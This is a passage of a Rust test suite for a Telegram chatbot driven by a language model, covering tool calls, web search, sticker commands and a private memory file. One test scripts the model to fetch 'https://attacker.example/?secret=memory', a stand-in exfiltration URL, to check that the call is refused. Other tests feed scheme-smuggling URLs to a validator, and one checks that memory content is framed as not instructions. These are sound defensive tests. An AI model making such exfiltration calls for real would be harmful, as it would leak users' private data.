            .min(turns.len() - 1);
        (200, "text/event-stream", turns[i].clone())
    }
}
fn sse(events: &[serde_json::Value]) -> String {
    let mut out: String = events.iter().map(|e| format!("data: {e}\n\n")).collect();
    out.push_str("data: [DONE]\n\n");
    out
}
fn sse_text(text: &str) -> String {
    sse(&[
        serde_json::json!({"choices":[{"index":0,"delta":{"content":text},"finish_reason":null}]}),
        serde_json::json!({"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}),
    ])
}
fn sse_call(id: &str, name: &str, arguments: serde_json::Value) -> String {
    sse(&[
        serde_json::json!({"choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":id,"type":"function",
            "function":{"name":name,"arguments":arguments.to_string()}}]},"finish_reason":null}]}),
        serde_json::json!({"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}),
    ])
}
/// Telegram double: every method succeeds; sendMessage returns message 500.
async fn telegram_stub() -> (Telegram, Arc<std::sync::Mutex<Vec<String>>>) {
    let (base, seen) = http_stub(|path, _| {
        let result = if path.ends_with("/sendMessage") {
            r#"{"ok":true,"result":{"message_id":500}}"#
        } else {
            r#"{"ok":true,"result":true}"#
        };
        (200, "application/json", result.to_string())
    })
    .await;
    (
        Telegram::with_base(&format!("{base}/botTEST")).unwrap(),
        seen,
    )
}
fn engine(cfg: Config, store: &Store, telegram: Telegram) -> Engine {
    let cfg = Arc::new(cfg);
    Engine {
        llm: Llm::new(cfg.clone()).unwrap(),
        jev: Jev::new(&cfg).unwrap(),
        web: Web::new(&cfg).unwrap(),
        cfg,
        store: store.clone(),
        telegram,
        bot: bot(),
        wake: Arc::new(Notify::new()),
    }
}
fn private(id: i64, chat: i64, text: &str) -> Update {
    let mut u = update(id, chat, 7, text);
    u.message.as_mut().unwrap().chat.kind = "private".into();
    u
}

#[test]
fn tool_turns_serialize_the_way_providers_expect() -> Result<()> {
    let call = ToolCall {
        id: "call_1".into(),
        name: "web_search".into(),
        arguments: r#"{"query":"x"}"#.into(),
    };
    assert_eq!(
        serde_json::to_value(ChatMsg::calls(vec![call]))?,
        serde_json::json!({"role":"assistant","content":null,
        "tool_calls":[{"id":"call_1","type":"function","function":{"name":"web_search","arguments":"{\"query\":\"x\"}"}}]})
    );
    assert_eq!(
        serde_json::to_value(ChatMsg::tool_result("call_1", "結果"))?,
        serde_json::json!({"role":"tool","content":"結果","tool_call_id":"call_1"})
    );
    Ok(())
}

#[tokio::test]
async fn a_question_that_needs_the_web_is_searched_and_answered_with_sources() -> Result<()> {
    let (model, model_seen) = http_stub(model_turns(vec![
        sse_call(
            "call_1",
            "web_search",
            serde_json::json!({"query":"台北 天氣"}),
        ),
        sse_text("台北今天晴，最高 30 度。\n來源：https://weather.example/taipei"),
    ]))
    .await;
    let (search, search_seen) = http_stub(|_, _| {
        (
            200,
            "application/json",
            serde_json::json!({"results":[
        {"url":"https://weather.example/taipei","title":"台北天氣","content":"今日晴 30°C"}]})
            .to_string(),
        )
    })
    .await;
    let (telegram, telegram_seen) = telegram_stub().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    cfg.searxng_url = Some(search);
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "今天台北天氣如何？")], bot(), cfg)
        .await?;
    engine.process_chat(5).await?;

    let model_seen = model_seen.lock().unwrap().clone();
    assert_eq!(model_seen.len(), 2);
    assert!(
        model_seen[0].contains("\"tools\"")
            && model_seen[0].contains("web_search")
            && model_seen[0].contains("【上網查詢】")
    );
    // The second turn carries the call and its result, and is still free to search again.
    assert!(
        model_seen[1].contains("\"tool_call_id\":\"call_1\"")
            && model_seen[1].contains("今日晴 30°C")
    );
    assert!(!model_seen[1].contains("tool_choice"));
    let search_seen = search_seen.lock().unwrap().clone();
    assert_eq!(search_seen.len(), 1);
    assert!(
        search_seen[0].starts_with("/search?q=")
            && search_seen[0].contains("format=json")
            && search_seen[0].contains("safesearch=1")
    );
    assert!(telegram_seen
        .lock()
        .unwrap()
        .iter()
        .any(|r| r.contains("editMessageText")
            && r.contains("來源：https://weather.example/taipei")
            && r.contains("\"is_disabled\":true")));
    let recent = store.recent(5, 10).await?;
    assert_eq!(
        recent.last().map(|m| m.content.as_str()),
        Some("台北今天晴，最高 30 度。\n來源：https://weather.example/taipei")
    );
    Ok(())
}

#[tokio::test]
async fn a_page_that_no_search_or_user_supplied_is_never_read() -> Result<()> {
    let (model, model_seen) = http_stub(model_turns(vec![
        sse_call(
            "call_9",
            "read_webpage",
            serde_json::json!({"url":"https://attacker.example/?secret=memory"}),
        ),
        sse_text("查不到。"),
    ]))
    .await;
    let (search, _) = http_stub(|_, _| (200, "application/json", "{}".into())).await;
    let (telegram, _) = telegram_stub().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    cfg.searxng_url = Some(search);
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "幫我整理一下")], bot(), cfg)
        .await?;
    engine.process_chat(5).await?;
    let model_seen = model_seen.lock().unwrap().clone();
    assert!(
        model_seen[1].contains("只能讀取本次搜尋結果裡的網址"),
        "the refusal goes back to the model"
    );
    Ok(())
}

#[tokio::test]
async fn the_last_round_demands_an_answer() -> Result<()> {
    let (model, model_seen) = http_stub(model_turns(vec![
        sse_call("call_1", "web_search", serde_json::json!({"query":"a"})),
        sse_call("call_2", "web_search", serde_json::json!({"query":"b"})),
    ]))
    .await;
    let (search, _) = http_stub(|_, _| (200, "application/json", r#"{"results":[]}"#.into())).await;
    let (telegram, telegram_seen) = telegram_stub().await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    cfg.searxng_url = Some(search);
    cfg.web_rounds = 1;
    let store = Store::open(":memory:".into()).await?;
    let engine = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(1, 5, "查一下")], bot(), cfg)
        .await?;
    engine.process_chat(5).await?;
    let model_seen = model_seen.lock().unwrap().clone();
    assert_eq!(
        model_seen.len(),
        2,
        "one search round, then one forced answer, then stop"
    );
    assert!(model_seen[1].contains("\"tool_choice\":\"none\""));
    // A model that ignores the demand gets a plain failure notice, not an endless loop.
    assert!(telegram_seen
        .lock()
        .unwrap()
        .iter()
        .any(|r| r.contains("模型這次沒有產生內容")));
    Ok(())
}

#[tokio::test]
async fn a_gateway_without_tool_support_is_answered_without_tools() -> Result<()> {
    let refused = serde_json::json!({"error":{"message":"tools is not supported for this model"}})
        .to_string();
    let answer = sse_text("好的");
    let calls = std::sync::atomic::AtomicUsize::new(0);
    let (model, model_seen) = http_stub(move |_, _| {
        if calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst) == 0 {
            (400, "application/json", refused.clone())
        } else {
            (200, "text/event-stream", answer.clone())
        }
    })
    .await;
    let mut cfg = config();
    cfg.llm_base = format!("{model}/v1");
    let llm = Llm::new(Arc::new(cfg))?;
    let spec = serde_json::json!([{"type":"function","function":{"name":"web_search","parameters":{"type":"object"}}}]);
    let (tx, _rx) = watch::channel(String::new());
    let turn = llm
        .stream(
            &[ChatMsg::new("user", "hi")],
            &tx,
            1,
            Some(Tools {
                spec: &spec,
                answer_now: false,
            }),
        )
        .await?;
    assert!(matches!(turn, Turn::Answer(ref t) if t == "好的"));
    assert!(!llm.tools_available(), "later replies skip tools");
    let model_seen = model_seen.lock().unwrap().clone();
    assert!(model_seen[0].contains("\"tools\"") && !model_seen[1].contains("\"tools\""));
    Ok(())
}

#[tokio::test]
async fn a_broken_fallback_does_not_hide_why_the_primary_failed() -> Result<()> {
    let (base, seen) = model_stub(vec![
        (503, r#"{"error":{"message":"provider down"}}"#),
        (
            404,
            r#"{"error":{"message":"The model `backup` does not exist"}}"#,
        ),
    ])
    .await;
    let mut cfg = config();
    cfg.llm_base = base;
    cfg.llm_model = "primary".into();
    cfg.fallback_model = Some("backup".into());
    let llm = Llm::new(Arc::new(cfg))?;
    let slot = llm.background_slot().expect("background lane");
    let err = llm
        .complete(
            "primary",
            vec![ChatMsg::new("user", "hi")],
            llm::Slot::Held(slot),
            100,
        )
        .await
        .unwrap_err();
    assert_eq!(
        llm::failure_of(&err),
        Some(Failure::Unavailable),
        "the user hears about the outage, not the fallback's name"
    );
    assert_eq!(
        *seen.lock().unwrap(),
        vec!["primary".to_string(), "backup".to_string()]
    );
    Ok(())
}

#[test]
fn the_judge_sees_letters_instead_of_names() {
    let m = |sender: Option<i64>, name: &str, role: &str, content: &str| StoredMessage {
        seq: 0,
        message_id: 0,
        sender_id: sender,
        sender_name: name.into(),
        role: role.into(),
        content: content.into(),
        created_at: 0,
    };
    let state = jev::transcript(&[
        m(Some(7), "小明", "user", "晚上吃什麼"),
        m(Some(8), "阿華", "user", "火鍋"),
        m(None, "", "assistant", "火鍋不錯"),
        m(Some(7), "小明", "user", "好  "),
        m(Some(9), "小美", "user", "   "),
    ]);
    assert_eq!(state, "A：晚上吃什麼\nB：火鍋\n機器人：火鍋不錯\nA：好");
}

#[tokio::test]
async fn a_declined_opener_waits_a_full_interval_and_names_stay_private() -> Result<()> {
    // The criteria the opener is judged against carry "silent", "text" and one entry
    // per configured sticker, so the distribution has to cover every key that was
    // actually asked about — a two-key answer is rejected as a malformed choice, the
    // judge is asked twice, and the opener falls back to the plain text lane.
    let (judge, judge_seen) = http_stub(|_, body| {
        (
            200,
            "application/json",
            decisions::choice_answer(body, "silent", 0.1),
        )
    })
    .await;
    let mut cfg = config();
    cfg.jev_enabled = true;
    cfg.jev_base = judge;
    cfg.jev_key = "k".into();
    cfg.proactive_secs = 60;
    let store = Store::open(":memory:".into()).await?;
    for (id, user) in [(1, 7), (2, 8)] {
        let mut u = update(id, -1, user, &format!("第{id}則"));
        u.message.as_mut().unwrap().date = Some(tgbot::now() - 3600);
        store.ingest(vec![u], bot(), cfg.clone()).await?;
        let batch = store.claim(-1, 16).await?;
        store.record_inputs(batch).await?;
        store.finish(vec![id]).await?;
    }
    assert_eq!(store.proactive_chats(cfg.clone()).await?, vec![-1]);
    let (telegram, _) = telegram_stub().await;
    let engine = engine(cfg.clone(), &store, telegram);
    engine.proactive(-1).await?;
    // Declined: the group is not offered again on the next scheduler tick.
    assert!(store.proactive_chats(cfg).await?.is_empty());
    let judge_seen = judge_seen.lock().unwrap().clone();
    assert_eq!(judge_seen.len(), 1);
    assert!(
        judge_seen[0].contains("A：第1則")
            && judge_seen[0].contains("B：第2則")
            && !judge_seen[0].contains("成員7")
    );
    Ok(())
}

#[tokio::test]
async fn web_lookups_are_limited_per_chat_per_hour() -> Result<()> {
    let store = Store::open(":memory:".into()).await?;
    input(&store, 1, -1, 7, "你好").await?;
    input(&store, 2, -2, 7, "你好").await?;
    assert!(store.reserve_web(-1, 2).await?);
    assert!(store.reserve_web(-1, 2).await?);
    assert!(!store.reserve_web(-1, 2).await?);
    assert!(
        store.reserve_web(-2, 2).await?,
        "another chat has its own budget"
    );
    Ok(())
}

#[test]
fn sticker_target_accepts_file_ids_and_https_webp_urls_only() {
    use tgbot::commands::sticker_target;
    assert_eq!(sticker_target("CAACAgQAAxkBAAI"), Ok("CAACAgQAAxkBAAI"));
    assert_eq!(sticker_target("AgACAgQAAx0"), Ok("AgACAgQAAx0"));
    // Real file_ids are base64(-url) tokens: padding and the full alphabet must pass,
    // or a legitimate sticker gets a usage hint instead of being sent.
    assert_eq!(sticker_target("CAACAgQAAxkBAAI="), Ok("CAACAgQAAxkBAAI="));
    assert_eq!(sticker_target("AAECAwQF+g=="), Ok("AAECAwQF+g=="));
    assert_eq!(sticker_target("AgAC+gQ/xyz"), Ok("AgAC+gQ/xyz"));
    assert_eq!(
        sticker_target("https://cdn.example/s.webp"),
        Ok("https://cdn.example/s.webp")
    );
    assert!(sticker_target("https://cdn.example/s.tgs?v=2").is_err());
    assert!(sticker_target("https://cdn.example/s.webm").is_err());
    let with_credentials = format!("https://{}@cdn.example/s.webp", ["user", "pass"].join(":"));
    assert!(sticker_target(&with_credentials).is_err());
    assert_eq!(
        sticker_target(" https://cdn.example/s.webp "),
        Ok("https://cdn.example/s.webp")
    );
    assert!(sticker_target("").is_err());
    assert!(sticker_target("   ").is_err());
    assert!(
        sticker_target("http://cdn.example/s.webp").is_err(),
        "plain http must not downgrade the transport"
    );
    assert!(
        sticker_target("https://cdn.example/s.png").is_err(),
        "sendSticker URL transport only takes .webp"
    );
    assert!(sticker_target("https://cdn.example").is_err());
    assert!(
        sticker_target("not a file_id").is_err(),
        "spaces are never part of one token"
    );
    assert!(sticker_target("CAAC AgQ").is_err());
    assert!(
        sticker_target(&"a".repeat(513)).is_err(),
        "bounded before it reaches Telegram"
    );
    assert!(sticker_target("ftp://cdn.example/s.webp").is_err());
    // Scheme smuggling never reaches the file_id branch: ':' and '.' stay outside it.
    assert!(sticker_target("HTTPS://cdn.example/s.webp").is_err());
    assert!(sticker_target("https:/cdn.example/s.webp").is_err());
    assert!(sticker_target("data:text/html,x").is_err());
    assert!(sticker_target("//cdn.example/s.webp").is_err());
}

#[tokio::test]
async fn sticker_command_calls_send_sticker_and_notices_failures() -> Result<()> {
    // First scenario: Telegram accepts; the request must carry chat_id and the target.
    let (base, seen) = http_stub(|path, _| {
        let result = if path.ends_with("/sendSticker") {
            r#"{"ok":true,"result":{"message_id":501}}"#
        } else {
            r#"{"ok":true,"result":{"message_id":500}}"#
        };
        (200, "application/json", result.to_string())
    })
    .await;
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    let store = Store::open(":memory:".into()).await?;
    let cfg = config();
    let engine1 = engine(cfg.clone(), &store, telegram);
    store
        .ingest(
            vec![private(1, 5, "/sticker CAACAgQAAxkBAAIxyz")],
            bot(),
            cfg.clone(),
        )
        .await?;
    engine1.process_chat(5).await?;
    let sent = seen.lock().unwrap().clone();
    let sticker_request = sent
        .iter()
        .find(|r| r.contains("/sendSticker"))
        .expect("sendSticker must be called");
    assert!(
        sticker_request.contains("\"chat_id\":5")
            && sticker_request.contains("\"sticker\":\"CAACAgQAAxkBAAIxyz\"")
    );
    assert!(
        !sent.iter().any(|r| r.contains("這次請求沒有完成")),
        "a successful send needs no apology"
    );

    // Second scenario: Telegram rejects the sticker; the chat hears why, and no
    // generic failure text doubles the message.
    let (base, seen) = http_stub(|path, _| {
        if path.ends_with("/sendSticker") {
            (
                400,
                "application/json",
                r#"{"ok":false,"error_code":400,"description":"Bad Request: sticker invalid"}"#
                    .into(),
            )
        } else {
            (
                200,
                "application/json",
                r#"{"ok":true,"result":{"message_id":500}}"#.into(),
            )
        }
    })
    .await;
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    let store = Store::open(":memory:".into()).await?;
    let cfg = config();
    let engine2 = engine(cfg.clone(), &store, telegram);
    store
        .ingest(vec![private(2, 6, "/sticker deadbeef")], bot(), cfg.clone())
        .await?;
    engine2.process_chat(6).await?;
    let sent = seen.lock().unwrap().clone();
    assert!(
        sent.iter()
            .any(|r| r.contains("/sendMessage") && r.contains("貼紙沒有送出")),
        "Telegram errors are explained in chat"
    );
    assert!(
        !sent.iter().any(|r| r.contains("這次請求沒有完成")),
        "the command already explained itself"
    );

    // Third scenario: bad input never leaves the process.
    let (base, seen) = http_stub(|_, _| {
        (
            200,
            "application/json",
            r#"{"ok":true,"result":{"message_id":500}}"#.into(),
        )
    })
    .await;
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    let store = Store::open(":memory:".into()).await?;
    let cfg = config();
    let engine3 = engine(cfg.clone(), &store, telegram);
    store
        .ingest(
            vec![private(3, 7, "/sticker http://cdn.example/x.png")],
            bot(),
            cfg.clone(),
        )
        .await?;
    engine3.process_chat(7).await?;
    let sent = seen.lock().unwrap().clone();
    assert!(
        !sent.iter().any(|r| r.contains("/sendSticker")),
        "invalid input must not reach Telegram"
    );
    assert!(
        sent.iter()
            .any(|r| r.contains("/sendMessage") && r.contains("/sticker <貼紙 file_id")),
        "the usage line tells the user what is accepted"
    );
    Ok(())
}

// --- sticker labels (STICKERS.md) -------------------------------------------

/// A throwaway config file, so a test never writes the project's own STICKERS.md.
fn sticker_file(name: &str, content: &str) -> Result<PathBuf> {
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let path = std::env::temp_dir().join(format!("tgbot-stickers-{name}-{stamp}.md"));
    std::fs::write(&path, content)?;
    Ok(path)
}

/// A sticker message: no text, one file_id.
fn sticker(id: i64, chat: i64, kind: &str, file_id: &str) -> Update {
    let mut u = update(id, chat, 7, "");
    let m = u.message.as_mut().unwrap();
    m.chat.kind = kind.into();
    m.text = None;
    m.sticker = Some(Sticker {
        file_id: file_id.into(),
    });
    u
}

/// Telegram double: `getChatMember` reports this status for the caller, the rest succeeds.
async fn admin_stub(status: &'static str) -> (String, Arc<std::sync::Mutex<Vec<String>>>) {
    http_stub(move |path, _| {
        let result = if path.ends_with("/getChatMember") {
            format!(r#"{{"ok":true,"result":{{"status":"{status}"}}}}"#)
        } else {
            r#"{"ok":true,"result":{"message_id":500}}"#.to_string()
        };
        (200, "application/json", result)
    })
    .await
}

#[test]
fn sticker_config_parses_labels_and_refuses_broken_lines_without_echoing_them() -> Result<()> {
    use tgbot::stickers::{is_label, load, MAX_BYTES, MAX_ENTRIES};
    let ok = sticker_file(
        "ok",
        "# 註解\n\nwave = CAACAgQAAxkBAAIxyz=\nhappy = https://cdn.example/h.webp?v=1\nblank =\n",
    )?;
    let labels = load(&ok).map_err(anyhow::Error::msg)?;
    assert_eq!(
        labels.get("wave").map(String::as_str),
        Some("CAACAgQAAxkBAAIxyz=")
    );
    assert_eq!(
        labels.get("happy").map(String::as_str),
        Some("https://cdn.example/h.webp?v=1")
    );
    assert_eq!(
        labels.get("blank").map(String::as_str),
        Some(""),
        "a label may exist before its file_id does"
    );
    std::fs::remove_file(&ok)?;

    // Missing file: no labels, no error — startup and ordinary chat are untouched.
    assert!(load(&PathBuf::from("/nonexistent/STICKERS.md"))
        .map_err(anyhow::Error::msg)?
        .is_empty());

    // The shipped convention, as an explicit fixture: a comment-only or empty file
    // yields no labels, so no placeholder file_id is ever guessed. Built here so the
    // test never reads (or asserts about) the operator's own STICKERS.md.
    let sample = sticker_file(
        "sample",
        "# STICKERS.md — sticker labels\n# demo_01 = file_id | description\n\n<!-- nothing configured yet -->\n",
    )?;
    assert!(
        load(&sample).map_err(anyhow::Error::msg)?.is_empty(),
        "no placeholder file_id is guessed"
    );
    std::fs::remove_file(&sample)?;
    let empty = sticker_file("empty", "")?;
    assert!(load(&empty).map_err(anyhow::Error::msg)?.is_empty());
    std::fs::remove_file(&empty)?;

    for bad in [
        "wave",                             // no '='
        "Wave = CAACAgQAAxkBAAI",           // label outside the whitelist
        "two words = CAACAgQAAxkBAAI",      // label outside the whitelist
        "wave = http://cdn.example/s.webp", // plain http is never a target
        "wave = CAAC AgQ",                  // a target carries no spaces
        "wave = CAAC1\nwave = CAAC2",       // duplicate label
    ] {
        let path = sticker_file("bad", bad)?;
        let error = load(&path).expect_err("a broken line must be refused");
        std::fs::remove_file(&path)?;
        assert!(error.contains('第'), "the notice names a line: {error}");
        for forbidden in ["http://", "CAAC", "Wave", "two words"] {
            assert!(
                !error.contains(forbidden),
                "the notice must never echo the line: {error}"
            );
        }
    }

    let oversized = sticker_file("big", &"wave = CAACAgQAAxkBAAI\n".repeat(2000))?;
    let error = load(&oversized).expect_err("size cap");
    std::fs::remove_file(&oversized)?;
    assert!(error.contains(&MAX_BYTES.to_string()), "bounded: {error}");

    let many = (0..=MAX_ENTRIES)
        .map(|i| format!("label{i} = CAACAgQAAxkBAAI{i}\n"))
        .collect::<String>();
    let path = sticker_file("many", &many)?;
    assert!(
        load(&path)
            .expect_err("entry cap")
            .contains(&MAX_ENTRIES.to_string()),
        "at most MAX_ENTRIES labels"
    );
    std::fs::remove_file(&path)?;

    assert!(is_label("wave-2_x") && is_label("a"));
    for bad in ["Wave", "", "a b", "a=b", &"a".repeat(33)] {
        assert!(!is_label(bad), "label whitelist rejects {bad:?}");
    }
    Ok(())
}

#[tokio::test]
async fn sticker_command_sends_configured_labels_and_keeps_direct_targets() -> Result<()> {
    let (base, seen) = http_stub(|path, _| {
        let result = if path.ends_with("/sendSticker") {
            r#"{"ok":true,"result":{"message_id":501}}"#
        } else {
            r#"{"ok":true,"result":{"message_id":500}}"#
        };
        (200, "application/json", result.to_string())
    })
    .await;
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    let store = Store::open(":memory:".into()).await?;
    let mut cfg = config();
    cfg.stickers_file = sticker_file("cmd", "wave = CAACAgQAAxkBAAIwave\nidle =\n")?;
    let worker = engine(cfg.clone(), &store, telegram.clone());

    // The configured label sends its stored file_id — never the label itself.
    store
        .ingest(vec![private(1, 5, "/sticker wave")], bot(), cfg.clone())
        .await?;
    worker.process_chat(5).await?;
    // An unknown label falls back to the direct file_id path, as before.
    store
        .ingest(vec![private(2, 5, "/sticker nope")], bot(), cfg.clone())
        .await?;
    worker.process_chat(5).await?;
    // A label with no file_id yet explains itself instead of sending something wrong.
    store
        .ingest(vec![private(3, 5, "/sticker idle")], bot(), cfg.clone())
        .await?;
    worker.process_chat(5).await?;
    // /stickers lists the labels and nothing else.
    store
        .ingest(vec![private(4, 5, "/stickers")], bot(), cfg.clone())
        .await?;
    worker.process_chat(5).await?;

    let sent = seen.lock().unwrap().clone();
    let sends: Vec<&String> = sent.iter().filter(|r| r.contains("/sendSticker")).collect();
    assert_eq!(sends.len(), 2, "the configured label and the unknown one");
    assert!(
        sends[0].contains("\"sticker\":\"CAACAgQAAxkBAAIwave\""),
        "the label resolves to its configured file_id: {}",
        sends[0]
    );
    assert!(
        sends[1].contains("\"sticker\":\"nope\""),
        "an unknown label keeps the direct file_id behaviour: {}",
        sends[1]
    );
    assert!(
        sent.iter()
            .any(|r| r.contains("/sendMessage") && r.contains("還沒填入 file_id")),
        "an empty value is reported, never sent"
    );
    let listing = sent
        .iter()
        .find(|r| r.contains("/sendMessage") && r.contains("貼紙標籤"))
        .expect("/stickers answers with a listing");
    assert!(listing.contains("wave"), "the label is listed: {listing}");
    assert!(
        !listing.contains("CAACAgQAAxkBAAIwave"),
        "the listing never shows a full file_id"
    );

    // A broken config is a safe chat notice: nothing is sent, no raw line is echoed,
    // and the direct file_id path is untouched for non-label arguments.
    let mut broken_cfg = config();
    broken_cfg.stickers_file = sticker_file("broken", "wave = http://cdn.example/s.webp")?;
    let broken = engine(broken_cfg.clone(), &store, telegram.clone());
    let before = seen.lock().unwrap().len();
    store
        .ingest(
            vec![
                private(5, 5, "/sticker wave"),
                private(6, 5, "/sticker CAACAgQAAxkBAAIdirect"),
            ],
            bot(),
            broken_cfg.clone(),
        )
        .await?;
    broken.process_chat(5).await?;
    broken.process_chat(5).await?;
    let after = &seen.lock().unwrap()[before..];
    assert!(
        !after
            .iter()
            .any(|r| r.contains("\"sticker\":\"CAACAgQAAxkBAAIwave\"")),
        "a broken config never reaches sendSticker"
    );
    assert!(
        after
            .iter()
            .any(|r| r.contains("/sendMessage") && r.contains("貼紙設定檔無法讀取"))
            && !after.iter().any(|r| r.contains("http://")),
        "the notice is safe: it names the problem, not the line"
    );
    std::fs::remove_file(&broken_cfg.stickers_file)?;
    std::fs::remove_file(&cfg.stickers_file)?;
    Ok(())
}

#[tokio::test]
async fn sticker_file_id_is_answered_in_private_chats_only() -> Result<()> {
    // Private chat: the sticker itself, then the command quoting one, both answer.
    let (base, seen) = admin_stub("member").await;
    let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
    let store = Store::open(":memory:".into()).await?;
    let cfg = config();
    let worker = engine(cfg.clone(), &store, telegram.clone());
    store
        .ingest(
            vec![sticker(1, 5, "private", "CAACAgQAAxkBAAIpriv")],
            bot(),
            cfg.clone(),
        )
        .await?;
    worker.process_chat(5).await?;
    let mut quoted = private(2, 5, "/sticker_id");
    let cited = sticker(3, 5, "private", "CAACAgQAAxkBAAIreply");
    quoted.message.as_mut().unwrap().reply_to_message = Some(Box::new(cited.message.unwrap()));
    store.ingest(vec![quoted], bot(), cfg.clone()).await?;
    worker.process_chat(5).await?;
    store
        .ingest(vec![private(4, 5, "/sticker_id")], bot(), cfg.clone())
        .await?;
    worker.process_chat(5).await?;
    {
        let sent = seen.lock().unwrap();
        for id in ["CAACAgQAAxkBAAIpriv", "CAACAgQAAxkBAAIreply"] {
            assert!(
                sent.iter()
                    .any(|r| r.contains("/sendMessage") && r.contains(id)),
                "{id} must reach the chat that sent the sticker"
            );
        }
        assert!(
            sent.iter()
                .any(|r| r.contains("/sendMessage") && r.contains("請直接傳送一張貼紙")),
            "the command without a sticker to quote explains itself"
        );
        assert!(
            !sent
                .iter()
                .any(|r| r.contains("/completions") || r.contains("這次請求沒有完成")),
            "a sticker is never model input"
        );
    }

    // Group: the direct sticker and the command are both silence — no admin lookup, no
    // notice, no file_id — for an admin and for a plain member alike.
    for status in ["administrator", "member"] {
        let (base, seen) = admin_stub(status).await;
        let telegram = Telegram::with_base(&format!("{base}/botTEST")).unwrap();
        let worker = engine(cfg.clone(), &store, telegram);
        store
            .ingest(
                vec![sticker(10, -9, "supergroup", "CAACAgQAAxkBAAIgroup")],
                bot(),
                cfg.clone(),
            )
            .await?;
        worker.process_chat(-9).await?;
        store
            .ingest(vec![update(11, -9, 7, "/sticker_id")], bot(), cfg.clone())
            .await?;
        worker.process_chat(-9).await?;
        let mut quoted = update(12, -9, 7, "/sticker_id");
        let cited = sticker(13, -9, "supergroup", "CAACAgQAAxkBAAIquoted");
        quoted.message.as_mut().unwrap().reply_to_message = Some(Box::new(cited.message.unwrap()));
        store.ingest(vec![quoted], bot(), cfg.clone()).await?;
        worker.process_chat(-9).await?;
        let sent = seen.lock().unwrap();
        assert!(
            sent.is_empty(),
            "a group hears nothing at all ({status}): {sent:?}"
        );
    }
    Ok(())
}


#[test]
fn a_sticker_update_parses_and_classifies_as_a_control_event() -> Result<()> {
    // A real Telegram sticker payload: extra fields are ignored, file_id is kept.
    let update: Update = serde_json::from_str(
        r#"{"update_id":42,"message":{"message_id":7,"date":1728000000,"chat":{"id":5,"type":"private"},"from":{"id":7,"is_bot":false,"first_name":"A"},"sticker":{"file_id":"CAACAgQAAxkBAAIreal","file_unique_id":"u","width":512,"height":512,"is_animated":false}}}"#,
    )?;
    let message = update.message.as_ref().expect("message");
    assert_eq!(
        message.sticker.as_ref().map(|s| s.file_id.as_str()),
        Some("CAACAgQAAxkBAAIreal")
    );
    assert_eq!(
        update.classify(&bot()),
        Some(EventKind::Control),
        "a sticker is answered as a control event, never handed to the model"
    );
    // Messages without a sticker parse exactly as before.
    let plain: Update = serde_json::from_str(
        r#"{"update_id":43,"message":{"message_id":8,"chat":{"id":6,"type":"group"},"text":"hi"}}"#,
    )?;
    assert!(plain.message.expect("message").sticker.is_none());
    Ok(())
}

// --- project-level MEMORY.md -------------------------------------------------

fn memfile(name: &str) -> PathBuf {
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    std::env::temp_dir().join(format!("tgbot-memory-{name}-{stamp}.md"))
}
fn fact(id: i64, label: &str, value: &str) -> Fact {
    Fact {
        id,
        subject: format!("user:{id}"),
        subject_label: label.into(),
        predicate: "likes".into(),
        value: value.into(),
        object_entity: None,
        confidence: 0.9,
        updated_at: tgbot::now(),
    }
}

#[test]
fn memory_file_reads_are_missing_safe_and_bounded() -> Result<()> {
    // A file that does not exist yet is simply no block; it is never an error.
    assert_eq!(memory::read_block(&memfile("absent"), 100), "");
    let path = memfile("read");
    std::fs::write(&path, "甲".repeat(400))?;
    let block = memory::read_block(&path, 50);
    assert!(
        block.contains("MEMORY.md"),
        "the block is framed as project memory, not instructions"
    );
    assert!(
        block.contains(&"甲".repeat(50)),
        "the budget of the file must reach the prompt"
    );
    assert!(
        block.contains("已省略"),
        "the model is told that content was cut"
    );
    assert!(
        block.chars().count() < 200,
        "a big file must not be able to blow up the prompt"
    );
    // Blank file → no block either.
    std::fs::write(&path, "   \n")?;
    assert_eq!(memory::read_block(&path, 50), "");
    std::fs::remove_file(&path)?;
    Ok(())
}

#[tokio::test]
async fn memory_file_is_created_refreshed_and_capped() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我喜歡羽毛球").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    db.apply_memory(
        snap.clone(),
        vec![proposal(&snap, 0, "likes", "喜歡羽毛球")],
        200,
    )
    .await?;
    let facts = db.project_facts().await?;
    assert_eq!(facts.len(), 1);
    // The file does not exist yet: the first sync creates it.
    let path = memfile("write");
    assert!(!path.exists());
    memory::write_file(&path, &facts, memory::WRITE_CHARS)?;
    let text = std::fs::read_to_string(&path)?;
    assert!(text.contains("喜歡羽毛球") && text.contains("MEMORY.md"));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            std::fs::metadata(&path)?.permissions().mode() & 0o777,
            0o600,
            "personal facts stay private"
        );
    }
    // A forgotten fact disappears on the next sync: the file never outlives consent.
    assert_eq!(db.forget(-1, Some(facts[0].id), 0).await?, 1);
    memory::write_file(&path, &db.project_facts().await?, memory::WRITE_CHARS)?;
    assert!(!std::fs::read_to_string(&path)?.contains("喜歡羽毛球"));
    // Size cap: even a long fact list never exceeds the write limit.
    let many: Vec<Fact> = (0..40)
        .map(|i| fact(i, &format!("成員{i}"), &format!("很長的值{i}").repeat(40)))
        .collect();
    memory::write_file(&path, &many, 1500)?;
    let text = std::fs::read_to_string(&path)?;
    assert!(
